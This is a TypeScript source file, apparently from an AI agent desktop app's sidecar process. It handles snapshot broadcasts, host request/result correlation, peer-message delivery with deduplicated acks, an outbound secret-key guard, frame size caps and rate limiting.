      this.send(connection, {
        kind: 'session-title',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        title,
      })
    }
  }

  /**
   * P4-5 — build + send the redacted accounts snapshot to one connection. Same
   * idiom as the other read-seams: `getSnapshot()` is a pure, throw-free read of
   * the live pool; the shared `send` path applies clone/JSON checks, the outbound
   * secret guard, and the size cap. Wrapped so a snapshot failure can never
   * strand the attaching connection.
   */
  private sendAccountsSnapshot(connection: Connection): void {
    this.sendDomainSnapshot(connection, this.accounts, 'accounts.snapshot', accounts => ({
      kind: 'accounts.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      accounts,
    }))
  }

  private broadcastAccountsSnapshot(): void {
    this.broadcastToConnections(connection => this.sendAccountsSnapshot(connection))
  }

  /**
   * One-shot: populate the pool's usage hints (accounts domain `refreshUsage` →
   * engine `fetchPoolUsage`, read-only) and re-broadcast the snapshot when real
   * usage lands. Guarded so it runs once per sidecar; the fetch itself is
   * 1-min-cached engine-side, though the post-turn poll invalidates that cache,
   * so in a busy session it is usually live. Fire-and-forget: any failure is
   * swallowed and the pre-fetch snapshot stands (never blocks attach or history
   * replay).
   */
  private refreshAccountsUsageOnce(): void {
    if (this.usageRefreshStarted || !this.accounts) {
      return
    }
    this.usageRefreshStarted = true
    void this.accounts
      .refreshUsage()
      .then(changed => {
        if (changed) {
          this.broadcastAccountsSnapshot()
        }
      })
      .catch(() => {})
  }

  /**
   * P4-15 — re-broadcast the workspace-trust snapshot after an accept persisted
   * (`trusted:true`), so every attached connection's gate clears. The read is
   * otherwise spawn-frozen; this is the ONE mutation path (mirrors the accounts
   * re-broadcast after a pool-changing verb).
   */
  private broadcastWorkspaceTrustSnapshot(): void {
    this.broadcastToConnections(connection => this.sendWorkspaceTrustSnapshot(connection))
  }

  /**
   * P4-14 — build + send the workspace-trust snapshot to one connection.
   * Spawn-time-frozen like settings: `getSnapshot()` is a pure read, no live
   * re-broadcast (a workspace switch spawns a new sidecar at the new cwd).
   */
  private sendWorkspaceTrustSnapshot(connection: Connection): void {
    this.sendDomainSnapshot(connection, this.workspaceTrust, 'workspace-trust.snapshot', workspaceTrust => ({
      kind: 'workspace-trust.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      workspaceTrust,
    }))
  }

  /**
   * P4-14 — build + send the diagnostics snapshot to one connection.
   * Pending reads emit nothing. Completion broadcasts once, and reconnects
   * reuse the retained aggregate without running installation checks again.
   */
  private sendDiagnosticsSnapshot(connection: Connection): void {
    this.sendDomainSnapshot(connection, this.diagnostics, 'diagnostics.snapshot', diagnostics => ({
      kind: 'diagnostics.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      diagnostics,
    }))
  }

  /**
   * P4-13 — build + send the RemoteSettings snapshot (bridge status + real
   * command-filter truth) to one connection. Same idiom as the other read-seams:
   * `getSnapshot()` is a pure, throw-free read; the shared `send` path applies
   * clone/JSON checks, the outbound secret guard, and the size cap.
   */
  private sendRemoteSettingsSnapshot(connection: Connection): void {
    this.sendDomainSnapshot(connection, this.remoteSettings, 'remoteSettings.snapshot', remoteSettings => ({
      kind: 'remoteSettings.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      remoteSettings,
    }))
  }

  private broadcastRemoteSettingsSnapshot(): void {
    this.broadcastToConnections(connection => this.sendRemoteSettingsSnapshot(connection))
  }

  /**
   * P4-19 — re-emit the (now-refreshed) settings snapshot to every attached
   * connection after a write lands, so the value editors and provenance badges
   * reflect the persisted change without a reconnect.
   */
  private broadcastSettingsSnapshot(): void {
    this.broadcastToConnections(connection => this.sendSettingsSnapshot(connection))
  }

  /* --------------------------------------------------------------------- *
   * HOST-REQUEST-PLANE (decisions/HOST-REQUEST-PLANE.md) — this sidecar's half.
   *
   * The one direction where this process is the CLIENT: it mints a request id,
   * emits `host.request` outbound, and waits for main's `host.result` on the
   * same id. Outbound rides the ordinary `send`, so `secretGuard` runs on the
   * request like every other frame (HR7); inbound is validated here at the trust
   * boundary like every other inbound kind (HR5).
   * --------------------------------------------------------------------- */

  /**
   * Ask main to do one bounded thing. Resolves with main's typed answer, or with
   * a typed local failure — NEVER hangs, and never throws at the caller.
   *
   * `requestId` is minted HERE and echoed on the result (the T5a analog
   * `history.loadEarlier.result` already uses). Nothing about the id authorizes
   * anything: it correlates one pending call and is forgotten on settle.
   */
  async requestHost<V extends HostRequestVerb>(
    verb: V,
    args: HostRequestArgs[V],
    options?: HostRequestOptions,
  ): Promise<HostRequestOutcome<V>> {
    if (this.connections.size === 0 || this.closed) {
      return {
        ok: false,
        error: { code: 'unavailable', message: 'not connected to the host' },
      }
    }
    const requestId = randomUUID()
    const frame: ServerFrame = {
      kind: 'host.request',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      requestId,
      verb,
      args,
    }
    return new Promise<HostRequestOutcome<V>>(resolve => {
      const timer = setTimeout(() => {
        // Settle, then forget: a late result for this id then matches nothing
        // and is dropped and logged, which is the designed behaviour (§2) rather
        // than a second resolution of a settled promise.
        this.pendingHostRequests.delete(requestId)
        resolve({
          ok: false,
          error: { code: 'timeout', message: 'the host did not answer in time' },
        })
      }, options?.timeoutMs ?? HOST_REQUEST_TIMEOUT_MS)
      timer.unref?.()
      this.pendingHostRequests.set(requestId, {
        verb,
        // Narrowing is safe and checked: the entry carries the schema for the
        // verb it was minted for, and `handleHostResult` parses `value` against
        // it before settling, so a result whose shape does not match the verb
        // that asked for it never reaches this resolve.
        settle: outcome => resolve(outcome as HostRequestOutcome<V>),
        timer,
        valueSchema: HOST_RESULT_VALUE_SCHEMAS[verb](),
      })
      let sent = false
      for (const connection of this.connections) {
        this.send(connection, frame)
        sent = true
      }
      if (!sent) {
        clearTimeout(timer)
        this.pendingHostRequests.delete(requestId)
        resolve({
          ok: false,
          error: { code: 'unavailable', message: 'not connected to the host' },
        })
      }
    })
  }

  /** HR5 — main's answer to one request this sidecar minted an id for. */
  private handleHostResult(message: unknown): void {
    const parsed = hostResultEnvelopeSchema().safeParse(message)
    if (!parsed.success) {
      // No `sendError`: this frame answers a request, so there is no renderer
      // click to retire, and the only honest record is the log line. The pending
      // entry stays until its own timeout settles it.
      this.log(
        `[sidecar] rejected host.result: ${
          parsed.error.issues[0]?.message ?? 'invalid message'
        }`,
      )
      return
    }
    const pending = this.pendingHostRequests.get(parsed.data.requestId)
    if (!pending) {
      // §2 — "a result whose id matches no pending request is dropped and logged
      // at the sidecar". This is also where a result that arrives after its own
      // timeout lands, which is why it is a log line and not an error.
      this.log('[sidecar] dropped host.result for an unknown request id')
      return
    }
    this.pendingHostRequests.delete(parsed.data.requestId)
    clearTimeout(pending.timer)
    if (parsed.data.ok) {
      // HR5 — the value is validated against the schema for the verb THIS
      // request asked for. A well-formed envelope carrying the wrong shape is a
      // failure the caller is told about, not something handed on for a tool to
      // discover by reading a field that is not there.
      const value = pending.valueSchema.safeParse(parsed.data.value)
      if (!value.success) {
        this.log(
          `[sidecar] rejected host.result value: ${
            value.error.issues[0]?.message ?? 'invalid value'
          }`,
        )
        pending.settle({
          ok: false,
          error: {
            code: 'internal_error',
            message: 'the host answered with an unexpected shape',
          },
        })
        return
      }
      pending.settle({
        ok: true,
        value: value.data as HostRequestValues[HostRequestVerb],
      })
      return
    }
    pending.settle({
      ok: false,
      error: {
        code: hostRequestErrorCode(parsed.data.error?.code),
        message: parsed.data.error?.message ?? 'the host refused the request',
      },
    })
  }

  

  /**
   * HR5 / §4 step 4 — one peer message, routed by main.
   *
   * It enters the engine command queue at `next` priority ON THE
   * TASK-NOTIFICATION PATH, never the prompt path: `enqueueMidTurnPrompt` stages
   * a `mode:'prompt'` command into the renderer's waiting-messages strip, which
   * would show a peer message as something the USER typed and hand it to the
   * user's own recall controls. A busy recipient reads this at the next tool
   * boundary (`src/query.ts`), an idle one starts a turn from
   * `drainOneTaskNotification`.
   *
   * `MessageOrigin` kind `peer` is the engine's own (`src/types/message.ts`), so
   * the provenance the transcript records is structural rather than sniffed out
   * of the text — the same discriminant `toSDKMessageOriginProp` carries to the
   * renderer for every other injected turn.
   *
   * Ack = CONSUMED, not enqueued (§4 step 6, reruled 2026-09-04). Acking at
   * enqueue was acking a promise this process could not keep: main spliced its
   * only copy out on that ack, the queue does not survive the process, and the
   * durable queue log is no help either — a task-notification enqueue rides the
   * ordinary batch with no flush (`src/utils/messageQueueManager.ts`) and
   * restore accepts only `mode:'prompt'` (`sessionResume.selectUndeliveredPrompts`).
   * So a recipient killed between the ack and the model reading the message lost
   * it outright, while its sender had already been told `queued_live` — widest
   * exactly when the recipient is BUSY, since a busy session does not drain
   * until its next tool boundary. The ack now goes from the two consumption
   * points instead (`announcePeerDelivery`, `drainOneTaskNotification`), which
   * makes `queued_live` true rather than changing what it says. The cost is
   * at-least-once delivery, paid for by the id recognition below.
   */
  private canQueuePeerDuringHandoff(reservation: string): boolean {
    if (this.conversationMutationInFlight || !this.activeTurn || !this.controller.isTurnActive() ||
        this.destinationHandoffOperation !== reservation) return false
    try {
      const state = readWorkspaceJump(this.sessionId)
      const live = this.controller.getWorkspaceHandoffSnapshot()
      if (!state || state.version !== 2 || !live || !isWorkspaceHandoffSnapshot(live) ||
          !workspaceJumpAllowsQueuedInput(state, live) ||
          state.appSessionId !== this.sessionId || state.engineSessionId !== this.engineSessionId ||
          state.operationId !== reservation || state.target.cwd !== getCwd() ||
          !state.consumed || state.continuation.outcome !== 'pending' ||
          live.appSessionId !== this.sessionId || live.engineSessionId !== this.engineSessionId ||
          live.operationId !== reservation || live.observerGeneration !== this.generation ||
          live.admissionGeneration !== this.generation ||
          live.sourceGeneration !== state.sourceGeneration ||
          live.continuationId !== state.continuation.id ||
          live.operationSha256 !== workspaceJumpOperationSha256(state) ||
          live.gate.mode !== 'held' || live.gate.reservationOperationId !== reservation ||
          live.gate.requiresUserReconciliation || live.record.kind !== 'valid') return false
      const record = live.record.record
      return record.consumed && record.inputCommitted && !record.cancellation &&
        !record.terminal && !record.notice && !record.reconciliation
    } catch {
      // Missing or unreadable durable evidence keeps main's unacked copy held.
      return false
    }
  }

  private handlePeerDeliver(message: unknown): void {
    // IDLE-PARK (decisions/IDLE-PARK.md §3, R2-F2) — same first line as
    // `handleSubmit`/`handlePromptRecall`/`handleHistoryLoadEarlier`, and here it
    // is the difference between main holding the message and nobody holding it.
    // A latched sidecar is exiting, but the exit is not synchronous: `index.ts`
    // `exitCleanly` closes the server, then awaits the transcript-lease release,
    // and the established connection carries frames the whole time. Enqueuing
    // here would put the message on a queue this process is about to drop, and
    // the ack below is precisely what tells main to forget its only copy — a
    // sender already answered `queued_live` for a message that then exists
    // nowhere. Refusing costs nothing instead: main keeps holding it and
    // redelivers on this row's next `ready` (§4 step 6), the same path it takes
    // for a delivery that arrives one moment later, after the exit. Silence is
    // the refusal — `peer.deliver` carries no requestId to answer, and main's
    // hold is released by the ack alone.
    const reservation = this.controller.getHandoffReservation()
    if (this.parking || this.controller.requiresHandoffReconciliation() ||
        (reservation && (!this.canQueuePeerDuringHandoff(reservation) ||
          (this.workspaceTrust && this.workspaceTrust.getSnapshot()?.trusted !== true)))) {
      this.log('[sidecar] peer message refused: session parking or workspace settlement')
      return
    }
    const parsed = peerDeliverMessageSchema().safeParse(message)
    if (!parsed.success) {
      // F20 — logged, not `sendError`d, for the same reason the park refusal
      // above is silent: this frame answers main, and an error frame here
      // reaches the reader as a session error for something nobody in front of
      // the app did. See `isMainOriginatedMessage`. The rejection itself is
      // unchanged: nothing is queued, no ack is owed, so main keeps its copy.
      this.log(
        `[sidecar] rejected peer.deliver: ${
          parsed.error.issues[0]?.message ?? 'invalid peer message'
        }`,
      )
      return
    }
    const delivered = parsed.data
    // At-least-once transport, effectively-once processing. A redelivery is
    // ordinary now, not exceptional: main re-sends anything unacked after this
    // row's next `ready`, and "unacked" covers a message the model already read
    // whose ack died with the process. Recognising the id is what keeps that
    // from showing the same message twice, and the re-ack is what finally
    // releases main's copy — without it main would hold a consumed message until
    // the delivery bound gave up on it.
    if (this.consumedPeerMessages.has(delivered.messageId)) {
      this.log('[sidecar] peer message already consumed: re-acking')
      this.sendPeerAck(delivered.messageId)
      return
    }
    // Already on THIS process's queue and not consumed yet. The ack it owes is
    // still owed, so there is nothing to say to main; enqueuing a second copy
    // would hand the model the same message twice inside one process.
    if (this.hasUnconsumedPeerMessage(delivered.messageId)) {
      this.log('[sidecar] peer message already queued: ignoring the duplicate')
      return
    }
    // `untagged` decides BOTH halves of "not framed as peer-sent" (§5): the
    // missing XML wrapper below, and the engine's own prose framing, which
    // `wrapCommandText` derives from the origin alone.
    //
    // That prose framing exists for the BUSY path only. It is applied when a
    // queued command becomes a mid-turn attachment (`src/utils/messages.ts`),
    // and an idle recipient's turn is started with the raw value instead (the
    // drain below submits `command.value`). A creation prompt always lands on a
    // fresh, idle session, so the framing never applies to it, and the flag
    // carried here is what keeps the `creationPrompt` shape correct wherever
    // the framing IS reached.
    const origin: MessageOrigin = {
      kind: 'peer',
      name: delivered.from,
      appSessionId: delivered.fromSessionId,
      ...(delivered.untagged === true ? {
        creationPrompt: true as const,
        ...(delivered.assignment && { assignment: delivered.assignment }),
      } : {}),
    }
    const value = delivered.untagged === true
      ? delivered.text
      : wrapCrossSessionMessage(delivered.from, delivered.text)
    // The uuid is what makes a BUSY recipient announceable at all. A running
    // turn drains this itself at a tool boundary and converts it into a
    // `queued_command` attachment, and the only thing it tells anyone about
    // that is `notifyCommandLifecycle`, which it fires ONLY for a command that
    // carries a uuid (`src/query.ts:2010`). Without one, a message the model
    // received and acted on had no transcript row anywhere.
    //
    // It is main's `messageId` rather than a fresh one, and that identity is the
    // whole dedupe store: the row this uuid ends up on — a real user entry on
    // the idle path, a `queued_command` attachment projected back into one on
    // the busy path — is what `seedConsumedPeerMessages` reads after a restart.
    // Minting a second id here would leave the transcript unable to say WHICH
    // peer message it recorded, and dedupe would need a store of its own.
    const uuid = this.peerQueueUuid(delivered.messageId)
    this.pendingPeerAnnouncements.set(uuid, { prompt: value, origin })
    this.unconsumedPeerMessages.set(uuid, delivered.messageId)
    enqueuePendingNotification({
      value,
      mode: 'task-notification',
      // §4 step 4 — `next`, ahead of worker results, behind a human prompt.
      priority: 'next',
      uuid,
      origin,
    })
  }

  /**
   * §4 step 4a's surviving half — publish this session's presence when it
   * CHANGES, so main can answer "is Bear busy, stuck, or done" without ever
   * reading engine event vocabulary.
   *
   * Both inputs are read from the SAME two sources the `ready` payload is built
   * from (`controller.getPendingPermissionRequests()` and the turn flags), which
   * is what makes the value at attach and the value on change the same fact
   * rather than two derivations that can disagree.
   *
   * `needs_user` outranks `running` because a peer waiting on a permission
   * prompt is the case a creator most needs to see, and it is not "busy". It
   * holds while the pending set is NON-EMPTY rather than flipping on the first
   * resolve, so two prompts answered out of order cannot report the session free
   * while one is still open — the engine keeps them in a map, and this reads its
   * size.
   */
  private currentPresence(): ActivityPresence {
    if (this.controller.getPendingPermissionRequests().length > 0) return 'needs_user'
    if (this.activeTurn || this.controller.isTurnActive() || this.inlineCommandActive || this.controller.hasUnresolvedToolEffects()) return 'running'
    return 'idle'
  }

  private sendActivity(connection: Connection, presence: ActivityPresence): void {
    this.send(connection, {
      kind: 'activity',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      presence,
      ...(this.workspaceObserver ? { workspace: this.workspaceObserver.getSnapshot() } : {}),
    })
  }

  /** Broadcast presence if, and only if, it moved. */
  private publishActivity(): void {
    if (this.connections.size === 0) return
    const presence = this.currentPresence()
    if (presence === this.lastPublishedPresence) return
    this.lastPublishedPresence = presence
    for (const connection of this.connections) {
      this.sendActivity(connection, presence)
    }
  }

  private send(connection: Connection, frame: ServerFrame): void {
    if ((frame.kind === 'workspace.handoff.state' || frame.kind === 'workspace.handoff.result') &&
        Buffer.byteLength(JSON.stringify(frame)) > MAX_HANDOFF_STATE_BYTES) {
      this.log('[sidecar] rejected oversized workspace handoff state')
      return
    }
    // F6 — outbound secret-key assertion on EVERY frame (events AND ready). The
    // engine is the sole secret owner; a token key must never cross IPC. This is
    // separate from JSON-safety (a token object is valid JSON). An error frame
    // is exempt (it is sidecar-authored and carries no session payload) to avoid
    // an infinite loop if the guard itself needs to report.
    if (frame.kind !== 'error') {
      const secret = scanForSecrets(frame)
      if (!secret.ok) {
        this.log(
          `[sidecar] BLOCKED outbound frame carrying secret key "${secret.key}" at ${secret.path} (F6)`,
        )
        // The offending key/path stays on stderr: the durable record gets the
        // kind and the mechanism only.
        this.onFrameDropped?.('secret_key', frame.kind)
        this.sendError(
          connection,
          undefined,
          'internal_error',
          'outbound frame blocked: contained a credential field',
          false,
        )
        return
      }
    }

    const trace = this.wrapOutboundFrame
      ? mintDeliveryTrace(
        ++this.deliverySequence,
        this.deliveryStreamEpoch,
        this.deliveryProcessInstanceId,
        undefined,
        undefined,
        connection.deliveryConnectionEpoch,
      )
      : null
    // These are emitted before encoding and write, respectively.  They are not
    // reconstructed by Electron after receipt, so a failed encode/write leaves
    // an honest causal trail.
    if (trace) {
      this.onDeliveryStage?.(trace, 'engine.produced', frame.kind)
      this.onDeliveryStage?.(trace, 'sidecar.received', frame.kind)
    }

    let encoded: Buffer
    try {
      const payload = this.wrapOutboundFrame
        ? this.wrapOutboundFrame(frame, trace!)
        : frame
      if (frame.kind === 'work.status' &&
          Buffer.byteLength(JSON.stringify(payload), 'utf8') + 4 > WORK_STATUS_MAX_BYTES) {
        this.log('[sidecar] dropped oversized work.status reply')
        this.onFrameDropped?.('oversize', frame.kind)
        return
      }
      encoded = encodeFrame(payload)
      // The delivery envelope is metadata-only and optional by contract, so it
      // must never cost a frame its delivery. A raw frame that fits below the
      // cap keeps its place on the wire; only the trace is dropped.
      if (encoded.byteLength > MAX_OUTBOUND_FRAME_BYTES && payload !== frame) {
        const bare = encodeFrame(frame)
        if (bare.byteLength <= MAX_OUTBOUND_FRAME_BYTES) {
          encoded = bare
          // Main mints a fresh trace for an envelope-less frame, so the stages
          // already emitted here and the ones recorded there describe the same
          // delivery under two ids. Main records that distinctly when it mints
          // one. This line is live-debugging detail only: it reaches the
          // descriptor through the legacy path, which keeps a category and drops
          // the text, so the durable record does not distinguish this from any
          // other sidecar failure. Source-side attribution needs its own
          // category or delivery stage, which neither vocabulary has yet.
          this.log(
            `[sidecar] delivery envelope dropped for oversize frame kind=${frame.kind}: trace overflow, source and host stages will not share a trace id`,
          )
        }
      }
    } catch (error) {
      this.log(
        `[sidecar] failed to encode frame kind=${frame.kind}: ${
          error instanceof Error ? error.message : String(error)
        }`,
      )
      this.onFrameDropped?.('encode_failed', frame.kind)
      return
    }

    // Sanity bound on outbound size (F3): trusted engine output may be large,
    // but a runaway is dropped rather than allowed to grow unbounded.
    if (encoded.byteLength > MAX_OUTBOUND_FRAME_BYTES) {
      this.log(
        `[sidecar] dropped oversized outbound frame kind=${frame.kind} (${encoded.byteLength} > ${MAX_OUTBOUND_FRAME_BYTES})`,
      )
      this.onFrameDropped?.('oversize', frame.kind)
      return
    }

    try {
      if (trace) this.onDeliveryStage?.(trace, 'sidecar.socket.queued', frame.kind)
      connection.socket.write(encoded, () => {
        if (trace) this.onDeliveryStage?.(trace, 'sidecar.socket.sent', frame.kind)
        if (frame.kind === 'ready') this.onConnectionReady?.()
      })
    } catch (error) {
      this.log(
        `[sidecar] write failed, dropping connection: ${
          error instanceof Error ? error.message : String(error)
        }`,
      )
      this.removeConnection(connection)
      try {
        connection.socket.end()
      } catch {
        // The connection is already inert. Transport teardown is best-effort.
      }
    }
  }

  /**
   * Error frames are the ONE outbound kind `send` exempts from the secret-key
   * guard (loop avoidance, see `send`), and several call sites forward raw
   * engine text — `String(error)` from a rejected verb. A failed vault unlink
   * carries the vault file path in its message, and `vaultFilePath` is a
   * SECURITY-MINIMUM §4 forbidden crossing. The guard would not have caught it
   * either way (it scans KEY names, not values), so bound the text and strip
   * absolute paths before it leaves.
   */
  /**
   * The one answer a submit gets (SubmitResultFrame). Unicast, like `sendError`:
   * it settles a copy held by the renderer that sent the submit, and no other
   * reader has one to settle.
   *
   * A submit with no `submitId` gets no answer, because there is no id to address
   * it with. That is every non-renderer caller (the boundary drain, a probe) plus
   * any renderer submit that keeps nothing back.
   */
  private answerSubmit(
    connection: Connection,
    submitId: string | undefined,
    outcome: { accepted: true; queued: boolean } | { accepted: false; code: ErrorFrame['code'] },
  ): void {
    if (submitId === undefined) return
    this.send(connection, {
      kind: 'submit.result',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      submitId,
      accepted: outcome.accepted,
      ...(outcome.accepted ? { queued: outcome.queued } : { code: outcome.code }),
    })
  }

  /**
   * A boundary rejection that may be refusing a SUBMIT: the error says why, and
   * the submit answer says which message it was. Used by the rejection sites that
   * run BEFORE `handleSubmit` (rate limit, strict keys, schema parse), where the
   * only thing known about the frame is its structure.
   *
   * The envelope checks (protocol version, session addressing) deliberately do
   * NOT call this: a frame that fails those is not speaking this sidecar's
   * protocol or is not addressed to it, so an answer frame buys nothing.
   */
  private rejectFrameWithSubmitAnswer(
    connection: Connection,
    payload: unknown,
    requestId: string | undefined,
    code: ErrorFrame['code'],
    message: string,
    retryable: boolean,
  ): void {
    this.sendError(connection, requestId, code, message, retryable)
    this.answerSubmit(connection, submitIdForRejectedFrame(payload), {
      accepted: false,
      code,
    })
  }

  private sendError(
    connection: Connection,
    requestId: string | undefined,
    code: Extract<ServerFrame, { kind: 'error' }>['code'],
    message: string,
    retryable: boolean,
  ): void {
    this.send(connection, {
      kind: 'error',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      requestId,
      code,
      message: redactErrorMessage(message),
      retryable,
    })
  }

  private admitFrameBytes(byteLength: number): boolean {
    if (byteLength <= MAX_FRAME_BYTES) return true
    const now = Date.now()
    if (now < this.bufferedReceiveWindowStart || now - this.bufferedReceiveWindowStart >= RATE_WINDOW_MS) {
      this.bufferedReceiveWindowStart = now
      this.bufferedReceiveBytes = 0
    }
    // Allow adjacent sender windows to straddle this receiver's window, but
    // bound hostile bytes before buffering/parsing, not just after JSON decode.
    if (this.bufferedReceiveBytes + byteLength > 2 * MAX_LARGE_SUBMIT_BYTES_PER_WINDOW) return false
    this.bufferedReceiveBytes += byteLength
    return true
  }

  private isPendingBrowserResult(payload: unknown): boolean {
    const message = (payload as { message?: { type?: unknown; requestId?: unknown } } | null)?.message
    if (message?.type !== 'host.result' || typeof message.requestId !== 'string') return false
    const pending = this.pendingHostRequests.get(message.requestId)
    return !!pending && isBrowserVerb(pending.verb)
  }

  private checkRate(connection: Connection, byteLength: number, questionReply: boolean, browserResult = false): boolean {
    const now = Date.now()
    if (now < connection.rateWindowStart || now - connection.rateWindowStart >= RATE_WINDOW_MS) {
      connection.rateWindowStart = now
      connection.rateCount = 0
    }
    connection.rateCount += 1
    if (connection.rateCount > MAX_FRAMES_PER_WINDOW) return false
    if (browserResult) {
      if (byteLength > MAX_BROWSER_RESULT_BYTES) return false
      if (now < this.browserReceiveWindowStart || now - this.browserReceiveWindowStart >= RATE_WINDOW_MS) {
        this.browserReceiveWindowStart = now
        this.browserReceiveBytes = 0
      }
      if (this.browserReceiveBytes + byteLength > MAX_BROWSER_RESULT_BYTES_PER_WINDOW) return false
      this.browserReceiveBytes += byteLength
    } else if (questionReply) {
      if (now < this.questionReceiveWindowStart || now - this.questionReceiveWindowStart >= RATE_WINDOW_MS) {
        this.questionReceiveWindowStart = now
        this.questionReceiveBytes = 0
      }
      if (this.questionReceiveBytes + byteLength > MAX_QUESTION_REPLY_BYTES_PER_WINDOW) return false
      this.questionReceiveBytes += byteLength
    } else if (byteLength > MAX_FRAME_BYTES) {
      if (now < this.largeReceiveWindowStart || now - this.largeReceiveWindowStart >= RATE_WINDOW_MS) {
        this.largeReceiveWindowStart = now
        this.largeReceiveBytes = 0
      }
      if (this.largeReceiveBytes + byteLength > MAX_LARGE_SUBMIT_BYTES_PER_WINDOW) return false
      this.largeReceiveBytes += byteLength
    }
    return true
  }
}

/**
 * F20 — the inbound kinds MAIN authors, and the reason it matters which side an
 * inbound rejection is reported to.
 *
 * `host.result` and `peer.deliver` are HOST-REQUEST-PLANE HR5's two; `app.park`
 * is IDLE-PARK §2's; `work.status` is main's read-only completion query. No
 * preload channel forwards any of them and no renderer can author one, so a
 * rejection of one answers MAIN. `sendError`, though, is
 * how the sidecar answers a READER: main forwards every error frame it does not
 * itself consume, through the attachment gate and into `replayBuffer`'s
 * retained class, which replays it on every reattach, and the renderer's
 * `rawMessageLog` latches it into the pane's error banner until a `ready` or a
 * transcript reset. Nothing downstream can tell the two apart, because these
 * kinds carry no renderer correlation id and the frame therefore leaves with
 * `requestId: undefined` — the same shape a genuine failure of something the
 * user just did has. So the recipient of a peer message saw a red banner for
 * internal traffic they never initiated.
 *
 * Correlating it back downstream would mean minting a marker on the wire and
 * teaching every reader of an error frame to ignore it; the provenance is
 * already known HERE, one line before `sendError` would erase it. So the
 * rejection is recorded where it is known: a sidecar log line, which is what
 * `handleHostResult` has always done and what the park latch already does for a
 * `peer.deliver` it refuses.
 *
 * This softens nothing. The frame is still rejected in full, still enqueues
 * nothing, and still owes no ack, so main keeps its copy, redelivers on the
 * row's next `ready`, and its own bound (`MAX_PEER_DELIVERY_ATTEMPTS`,
 * `app/main/peerRequestPlane.ts`) reports the refusal to the SENDING model,
 * which is the sender's typed answer rather than a stranger's banner. Every
 * renderer-authored kind keeps its error frame unchanged.
 */
const MAIN_ORIGINATED_MESSAGE_TYPES = new Set([
  'lid.work',
  'work.status',
  'host.result',
  'workspace.handoff',
  'peer.deliver',
  'app.park',
  'account.profileSignedOut',
])

function isMainOriginatedMessage(message: unknown): boolean {
  if (typeof message !== 'object' || message === null) return false
  const type = (message as { type?: unknown }).type
  return typeof type === 'string' && MAIN_ORIGINATED_MESSAGE_TYPES.has(type)
}

/**
 * Extract only the fixed-position correlation value from an otherwise rejected
 * frame. This deliberately precedes schema validation, so malformed verbs can
 * still settle their renderer-side pending state without trusting any action
 * field they carry.
 */
function requestIdForRejectedFrame(payload: unknown): string | undefined {
  if (typeof payload !== 'object' || payload === null) return undefined
  const message = (payload as { message?: unknown }).message
  if (typeof message !== 'object' || message === null) return undefined
  const requestId = (message as { requestId?: unknown }).requestId
  return typeof requestId === 'string' &&
    requestId.length > 0 &&
    requestId.length <= MAX_TEXT_FIELD_CHARS
    ? requestId
    : undefined
}

/**
 * The renderer's submit correlation id (SubmitOptions.submitId), validated
 * sidecar-locally rather than by the engine's shared `appClientMessageSchema`.
 *
 * It has to be a separate schema because the shared one is deliberately NOT
 * extended (the WS server shares it) and its `options` object STRIPS unknown
 * keys, so the parsed message the dispatcher receives has already lost this
 * field. Read it off the RAW message instead, with the same bound every other
 * renderer-minted id carries. Fail-closed: present-but-malformed rejects the
 * whole submit rather than dropping the field and leaving the renderer waiting
 * for an answer that would never be addressed.
 */
const submitCorrelationSchema = z.object({
  options: z
    .object({
      submitId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS).optional(),
      composer: z.boolean().optional(),
    })
    .optional(),
})

/**
 * The submit correlation id of a frame that is being REJECTED before
 * `handleSubmit` could parse it (a rate limit, a strict-key violation, a schema
 * failure). Deliberately structural and permissive about everything else, like
 * `requestIdForRejectedFrame`: it lets a refused submit settle the renderer's
 * retained copy without trusting any other field the frame carries.
 */
function submitIdForRejectedFrame(payload: unknown): string | undefined {
  if (typeof payload !== 'object' || payload === null) return undefined
  const message = (payload as { message?: unknown }).message
  if (typeof message !== 'object' || message === null) return undefined
  if ((message as { type?: unknown }).type !== 'app.submit') return undefined
  const options = (message as { options?: unknown }).options
  if (typeof options !== 'object' || options === null) return undefined
  const submitId = (options as { submitId?: unknown }).submitId
  return typeof submitId === 'string' &&
    submitId.length > 0 &&
    submitId.length <= MAX_TEXT_FIELD_CHARS
    ? submitId
    : undefined
}

/**
 * Outbound bound on an error frame's `message`. Errors are diagnostics, not a
 * data channel; the full text still reaches the sidecar's own stderr log.
 */
const MAX_ERROR_MESSAGE_CHARS = 1_000

/**
 * A user prompt on the engine's command queue that THIS session owes a turn.
 * `agentId === undefined` addresses the main thread, matching the filter the
 * engine's own mid-turn drain applies (`src/query.ts:1641`), so a subagent's
 * queued work is never mistaken for the user's.
 *
 * Deliberately does NOT require a string value. A composer submit carrying an
 * image is a `ContentBlockParam[]` (`buildSubmitPrompt`), and `QueuedCommand`
 * `value` is the same union as `AppSessionPrompt`, so the array is a prompt
 * this session owes a turn exactly like the text case. Narrowing to strings
 * made all three consumers blind to it at once: the depth cap stopped counting
 * it (defeating the accumulation bound `MAX_QUEUED_PROMPTS` exists to impose),
 * the boundary drain stopped rescuing it, and the park gate stopped holding —
 * so a mid-turn image message the running turn never drained was broadcast to
 * the transcript and then silently lost. Its twin below stays string-only on
 * purpose: that one's payload becomes banner text.
 */
function isDeliverableParentPrompt(command: QueuedCommand): boolean {
  return command.mode === 'prompt' && command.agentId === undefined
}

type BatchableParentPrompt = QueuedCommand & { uuid: NonNullable<QueuedCommand['uuid']> }

function isBatchableParentPrompt(command: QueuedCommand): command is BatchableParentPrompt {
  if (!command.uuid || command.origin || command.isMeta) return false
  // QueryEngine reads the last block as the command when that block is text.
  const last = typeof command.value === 'string' ? undefined : command.value.at(-1)
  const text = typeof command.value === 'string' ? command.value : last?.type === 'text' ? last.text : ''
  return !text.trimStart().startsWith('/')
}

function isCloseCancellablePrompt(command: QueuedCommand, knownManual: boolean): boolean {
  return isDeliverableParentPrompt(command) && !command.isMeta && command.uuid !== undefined &&
    (command.origin?.kind === 'question-reply' || knownManual && command.origin === undefined)
}

